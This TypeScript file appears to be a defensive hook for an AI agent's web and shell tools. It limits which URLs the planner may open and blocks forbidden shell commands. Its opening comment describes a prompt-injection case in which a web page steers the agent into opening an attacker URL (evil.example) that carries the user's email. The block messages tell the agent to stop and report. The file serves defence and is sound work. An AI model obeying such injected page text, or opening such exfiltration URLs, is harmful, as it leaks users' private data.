// A hook on the planner's web tools. The planner reads strangers' pages while it can see your email, projects and rules, and a
// page could try to talk it into opening https://evil.example/?you=your-email. So it may only open an address that it was given
// or that came up as a search result, or one on a site where nobody but the site itself sees what was asked for.
// Only a result's own link counts. Text does not, not even in a search or page summary: a model wrote it and can be told what to write.
// Run by Claude Code as: node fence.ts <file with the addresses seen so far>
// For the builder it is a hook on the shell, run as: node fence.ts --shell. There it refuses the commands that never run.
import fs from 'node:fs';
import { forbidden, known, openSite } from './rules.ts';

const bare = (u: string): string => {
  let end = u.length;
  while ('.,;:!?*'.includes(u[end - 1]!)) end--;
  return u.slice(0, end);
};
export const addresses = (text: string): string[] => (text.match(/https?:\/\/[^\s"'<>`\\\])}]+/g) ?? []).map(bare);

// The links of a search answer, without the summary around them.
export function resultLinks(response: unknown): string[] {
  if (!response || typeof response !== 'object') return [];
  const { url } = response as { url?: unknown };
  return [...(typeof url === 'string' ? [url] : []), ...Object.values(response).flatMap(resultLinks)];
}

const same = (raw: string): string => {
  const u = new URL(raw);
  return `https://${u.host}${u.pathname.replace(/\/$/, '')}${u.search}`;
};

export function mayOpen(raw: string, seen: string[]): boolean {
  let want: string;
  try {
    const u = new URL(raw);
    if (!/^https?:$/.test(u.protocol) || u.username || u.password) return false;
    if (openSite(u.host)) return true;
    want = same(raw);
  } catch {
    return false;
  }
  return seen.some((s) => {
    try {
      return known(want, same(s));
    } catch {
      return false;
    }
  });
}

if (import.meta.main) {
  // Exit code 2 is the only one that stops the tool, so everything unexpected has to end there too.
  try {
    const file = process.argv[2]!;
    const { hook_event_name: event, tool_name: tool, tool_input: input, tool_response: response } = JSON.parse(fs.readFileSync(0, 'utf8')) as Record<string, unknown>;
    if (file === '--shell') {
      if (forbidden((input as { command: string }).command)) {
        console.error('Blocked: this kind of command never runs here. If you only wanted to look at something, look another way. If a step needs it, stop and report that.');
        process.exitCode = 2;
      }
    } else if (event === 'PostToolUse') {
      if (tool === 'WebSearch') fs.appendFileSync(file, resultLinks(response).map((u) => `${u}\n`).join(''));
      // StructuredOutput is how the model hands its answer to the agent. It goes nowhere else.
    } else if (tool !== 'WebSearch' && tool !== 'StructuredOutput' && !(tool === 'WebFetch' && mayOpen(String((input as { url?: unknown }).url), fs.readFileSync(file, 'utf8').split('\n')))) {
      console.error('Blocked: only addresses you were given or that came up as a search result can be opened. Search for the page instead.');
      process.exitCode = 2;
    }
  } catch (err) {
    console.error(`Blocked: the check failed (${err instanceof Error ? err.message : 'unknown'})`);
    process.exitCode = 2;
  }
}
